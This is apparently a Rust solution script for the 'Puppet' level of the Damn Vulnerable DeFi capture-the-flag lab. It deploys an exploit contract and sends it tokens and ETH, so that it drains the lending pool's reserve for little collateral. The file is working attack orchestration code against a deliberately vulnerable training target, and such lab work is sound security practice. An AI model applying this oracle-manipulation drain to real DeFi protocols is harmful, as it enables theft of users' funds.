//! Damn Vulnerable DeFi — Puppet.
//!
//! Borrow the pool's whole reserve for little collateral.

use alloy::providers::Provider as _;
use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::puppet::*;

alloy::sol!(
    #[sol(rpc)]
    PuppetExploit,
    "out/DvdPuppet.sol/PuppetExploit.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let setup = crate::clanker::roles()?;
        let provider = offender.provider();
        let pool = PuppetPool::new(target.address, provider.clone());
        let exchange = pool.uniswapPair().call().await?;
        let token = DamnValuableToken::new(target.token, provider.clone());
        let tokens = token.balanceOf(offender.address()).call().await?;
        let eth = provider.get_balance(offender.address()).await?;

        let exploit = PuppetExploit::deploy(setup.provider().clone()).await?;
        token
            .transfer(*exploit.address(), tokens)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        exploit
            .attack(
                target.token,
                exchange,
                target.address,
                target.recovery,
                tokens,
            )
            .value(eth - ctf::to_ether(1))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
